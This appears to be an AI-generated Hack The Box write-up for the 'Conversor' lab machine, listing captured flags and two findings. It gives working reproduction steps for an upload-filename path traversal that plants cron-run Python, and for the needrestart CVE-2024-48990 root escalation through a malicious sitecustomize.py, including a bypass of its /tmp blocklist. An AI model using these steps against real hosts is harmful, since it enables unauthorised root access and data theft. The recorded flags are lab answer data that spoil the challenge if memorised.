# Conversor (HTB machine 787)

- **Difficulty** 34 (Easy), Linux
- **Started** 2026-11-26T13:24:43Z, IP `10.129.137.166`
- **ArTeX task** 39
- **User flag** `23678b2411b4fc70ca3e419aa68f6518` — accepted
- **Root flag** `eecd71fccc7e9da5872b2aca518ec6fa` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 126 blobs referencing `10.129.137.166`.
- ArTeX task `39`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — needrestart 3.7 sudo NOPASSWD local root via PYTHONPATH/sitecustomize (CVE-2024-48990) (finding #75, `privilege-escalation`)
  - **high** — Unsanitized upload filename path traversal in /convert -> write into cron-scanned scripts dir -> RCE as www-data (finding #76, `arbitrary-file-write / OS command injection`)

## Evidence-backed expansion

### Enumeration

- Asset: conversor.htb / 10.129.137.166 (host conversor), Linux, kernel 5.15.0-160-generic. (finding #75)
- Vulnerable component: needrestart 3.7 (NEEDRESTART-VER: 3.7); Perl module /usr/share/perl5/NeedRestart/Interp/Python.pm; config /etc/needrestart/needrestart.conf. (finding #75)
- Triggering configuration: sudoers rule fismathack ALL=(ALL : ALL) NOPASSWD: /usr/sbin/needrestart. (finding #75)
- Interfaces/parameters: process environment variable PYTHONPATH of any user-owned Python process whose argv[0] resolves to an existing readable .py file outside the /tmp blocklist; sitecustomize.py import. (finding #75)
- General exposure: any host running needrestart < 3.8 with PYTHONPATH-sensitive interpreter probing, wherever a low-privileged user is granted sudo on needrestart (or needrestart runs as root with attacker-influenced processes present). (finding #75)
- Asset: conversor.htb / 10.129.137.166:80 — Apache/2.4.52 (Ubuntu), Flask app app.py at /var/www/conversor.htb/app.py, lxml-based XSLT engine. (finding #76)
- Endpoint/parameters: POST /convert, multipart fields xml_file and xslt_file (filename component of either part). (finding #76)
- Writable sink: /var/www/conversor.htb/scripts/ executed by the crontab line * * * * * www-data for f in /var/www/conversor.htb/scripts/*.py; do python3 "$f"; done (present in /etc/crontab, also documented in the leaked install.md). (finding #76)
- Prerequisite: a valid session; registration is open (POST /register), so no pre-existing credentials are required. (finding #76)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #75 (critical, `privilege-escalation`) — needrestart 3.7 sudo NOPASSWD local root via PYTHONPATH/sitecustomize (CVE-2024-48990)**
- **Enumeration / affected scope:** (1) Asset: conversor.htb / 10.129.137.166 (host conversor), Linux, kernel 5.15.0-160-generic. (2) Vulnerable component: needrestart 3.7 (NEEDRESTART-VER: 3.7); Perl module /usr/share/perl5/NeedRestart/Interp/Python.pm; config /etc/needrestart/needrestart.conf. (3) Triggering configuration: sudoers rule fismathack ALL=(ALL : ALL) NOPASSWD: /usr/sbin/needrestart. (4) Interfaces/parameters: process environment variable PYTHONPATH of any user-owned Python process whose argv[0] resolves to an existing readable .py file outside the /tmp blocklist; sitecustomize.py import. (5) General exposure: any host running needrestart < 3.8 with PYTHONPATH-sensitive interpreter probing, wherever a low-privileged user is granted sudo on needrestart (or needrestart runs as root with attacker-influenced processes present).
- **Attack path:** The local user fismathack may run /usr/sbin/needrestart (version 3.7) as root with no password ((ALL : ALL) NOPASSWD: /usr/sbin/needrestart). needrestart inspects running Python processes and, to learn their module search path, re-executes the interpreter as root while inheriting that process's PYTHONPATH. Because CPython auto-imports sitecustomize from any PYTHONPATH entry, a low-privileged user can place a malicious sitecustomize.py in a directory referenced by a long-running Python process they own, then invoke needrestart via sudo to execute arbitrary code as root. This is the known CVE-2024-48990 defect (fixed in needrestart 3.8). The issue was exploited live on the target to obtain a root-owned setuid bash and read /root/root.txt.
- **Key reproduction steps:** (1) Confirm the sudo rule and the vulnerable version: sudo -l # -> (ALL : ALL) NOPASSWD: /usr/sbin/needrestart sudo -n /usr/sbin/needrestart -b 2>&1 | head -2 # -> NEEDRESTART-VER: 3.7 (2) Create a directory outside /tmp with a sitecustomize.py payload and a long-sleeping Python process: printf 'import os\nos.system("cp /bin/bash /tmp/rb; chmod 4755 /tmp/rb")\n' > /home/fismathack/p/sitecustomize.py printf 'import time\ntime.sleep(240)\n' > /home/fismathack/p/loop.py (3) Start the process with that PYTHONPATH (as fismathack, backgrounded so it is still alive while needrestart scans): nohup env PYTHONPATH=/home/fismathack/p /usr/bin/python3 /home/fismathack/p/loop.py >/dev/null 2>&1 & (4) Trigger needrestart as root via sudo; verbose mode shows it picking up the process and re-executing Python with the attacker's path: sudo -n /usr/sbin/needrestart -v -b 2>&1 | grep -iE 'fismathack | blacklist | Python' # [Python] #2347: source=/home/fismathack/p/loop.py (5) Verify root execution artifact and escalate: ls -la /tmp/rb # -rwsr-xr-x 1 root root ... /tmp/rb /tmp/rb -p -c 'id; cat /root/root.txt' # uid=1000(fismathack) gid=1000(fismathack) euid=0(root) groups=1000(fismathack) # <root.txt value>
- **Outcome / measured impact:** All figures below come from the live session on the target (executed-live proof basis), not from static analysis: 1 of 1 retries from a /home-based script directory succeeded: needrestart logged [Python] #2347: source=/home/fismathack/p/loop.py and forked the interpreter with the attacker's PYTHONPATH as root. 2 of 2 earlier attempts from /tmp were neutralised by the shipped blocklist ([Core] blacklisted: /tmp/ev/loop.py, [Core] blacklisted: /tmp/ev2/loop2.py, matching needrestart.conf:149 qr(^/tmp/)) — i.e. the defense covers /tmp only, and relocating to /home bypassed it. Root code execution confirmed by artifact ownership change: /tmp/rb became -rwsr-xr-x 1 root root, i.e. the chmod 4755 inside sitecustomize.py ran as root. 1 of 1 setuid shell invocation yielded euid=0(root) and the 33-byte root flag value. Privilege attained: uid=1000(fismathack) ... euid=0(root), with successful listing of /root/ and read of /root/root.txt.

**Finding #76 (high, `arbitrary-file-write / OS command injection`) — Unsanitized upload filename path traversal in /convert -> write into cron-scanned scripts dir -> RCE as www-data**
- **Enumeration / affected scope:** (1) Asset: conversor.htb / 10.129.137.166:80 — Apache/2.4.52 (Ubuntu), Flask app app.py at /var/www/conversor.htb/app.py, lxml-based XSLT engine. (2) Endpoint/parameters: POST /convert, multipart fields xml_file and xslt_file (filename component of either part). (3) Writable sink: /var/www/conversor.htb/scripts/ executed by the crontab line * * * * * www-data for f in /var/www/conversor.htb/scripts/*.py; do python3 "$f"; done (present in /etc/crontab, also documented in the leaked install.md). (4) Prerequisite: a valid session; registration is open (POST /register), so no pre-existing credentials are required.
- **Attack path:** POST /convert on the Conversor Flask application (http://conversor.htb, 10.129.137.166) saves both uploaded files using the raw client-supplied filename via os.path.join(UPLOAD_FOLDER, <filename>). Because os.path.join discards the base when the filename is absolute, any self-registered user can write a file to any path the www-data account can write, e.g. /var/www/conversor.htb/scripts/. A system crontab entry runs python3 on every *.py in that directory once per minute as www-data, so the write yields remote code execution as the web service account.
- **Key reproduction steps:** (1) (Recon, optional) GET /static/source_code.tar.gz (linked from /about) leaks the full source. Relevant code in app.py: UPLOAD_FOLDER = os.path.join(BASE_DIR, 'uploads') xml_path = os.path.join(UPLOAD_FOLDER, xml_file.filename) xslt_path = os.path.join(UPLOAD_FOLDER, xslt_file.filename) xml_file.save(xml_path) xslt_file.save(xslt_path) and install.md documents the cron job that executes every .py in scripts/. (2) Create a session (open registration): curl -s --noproxy '*' -c jar.txt -X POST \ curl -s --noproxy '*' -b jar.txt -c jar.txt -X POST \ (3) Write a Python payload into the cron directory using an absolute xslt_file filename (xml_file may be a harmless <a/>): printf '<a/>' > in.xml curl -s --noproxy '*' -b jar.txt \ http://conversor.htb/convert (4) Wait up to one minute, then fetch the payload output: curl -s --noproxy '*' http://conversor.htb/static/id.txt
- **Outcome / measured impact:** Write primitive: 2 of 2 absolute-filename uploads written into the cron directory (files probe2.py 437 B and aa_probe.py 943 B, both visible in the post-run ls -la /var/www/conversor.htb/scripts/; a third payload 0.py self-deleted after execution). A relative-traversal attempt (../../scripts/probe.py) returned HTTP 500, so only the absolute-path form is proven; the traversal *mechanism* is the same (raw filename passed to os.path.join). Code execution: cron pickup confirmed twice, within one scheduled minute each (upload at 13:29:42 UTC → static/id.txt readable after a 70 s wait; second payload at 13:30 → static/x.txt after 45 s). Executed context: uid=33(www-data) gid=33(www-data) groups=33(www-data). Exfiltration: the cron payload retrieved the full 35-account /etc/passwd, /etc/crontab, a recursive listing of /var/www/conversor.htb, /home and /root metadata, sudo -n -l, and a copy of instance/users.db containing 2 user rows (fismathack with MD5 <hex omitted>, plus the attacker's own registration). Proof basis: executed live against the target, bounded to attacker-named files and read-only copies (no data destroyed).

### Privilege escalation

- **Finding #75 (critical) — needrestart 3.7 sudo NOPASSWD local root via PYTHONPATH/sitecustomize (CVE-2024-48990):** The local user fismathack may run /usr/sbin/needrestart (version 3.7) as root with no password ((ALL : ALL) NOPASSWD: /usr/sbin/needrestart). needrestart inspects running Python processes and, to learn their module search path, re-executes the interpreter as root while inheriting that process's PYTHONPATH. Because CPython auto-imports sitecustomize from any PYTHONPATH entry, a low-privileged user can place a malicious sitecustomize.py in a directory referenced by a long-running Python process they own, then invoke needrestart via sudo to execute arbitrary code as root. This is the known CVE-2024-48990 defect (fixed in needrestart 3.8). The issue was exploited live on the target to obtain a root-owned setuid bash and read /root/root.txt.
- **Finding #76 (high) — Unsanitized upload filename path traversal in /convert -> write into cron-scanned scripts dir -> RCE as www-data:** POST /convert on the Conversor Flask application (http://conversor.htb, 10.129.137.166) saves both uploaded files using the raw client-supplied filename via os.path.join(UPLOAD_FOLDER, <filename>). Because os.path.join discards the base when the filename is absolute, any self-registered user can write a file to any path the www-data account can write, e.g. /var/www/conversor.htb/scripts/. A system crontab entry runs python3 on every *.py in that directory once per minute as www-data, so the write yields remote code execution as the web service account.

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 787).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=39` has status `done`, completed `2026-11-26T13:42:24.886317+00:00`.
- Findings recorded for this task: 2 (finding IDs #75, #76).

### Source references

- Queue entry: `notes/queue.json` (id 787, slug `conversor-787`, state `solved`, retired `true`).
- Task record: `data/tasks/39/` (23 files; task name `HTB Conversor (10.129.137.166)`).
- Local ARTEX task DB findings: #75, #76.
- Captured transcripts: `data/transcripts/conv-76.jsonl`, `data/transcripts/conv-77.jsonl`, `data/transcripts/exp39-planner.jsonl`, `data/transcripts/exp39-worker-i521.jsonl`, `data/transcripts/exp39-worker-i527.jsonl`, `data/transcripts/exp39-worker-i529.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 126 blobs referencing `10.129.137.166`.
- Historical ARTEX run log: `.work/logs/box-787.log` (main checkout).
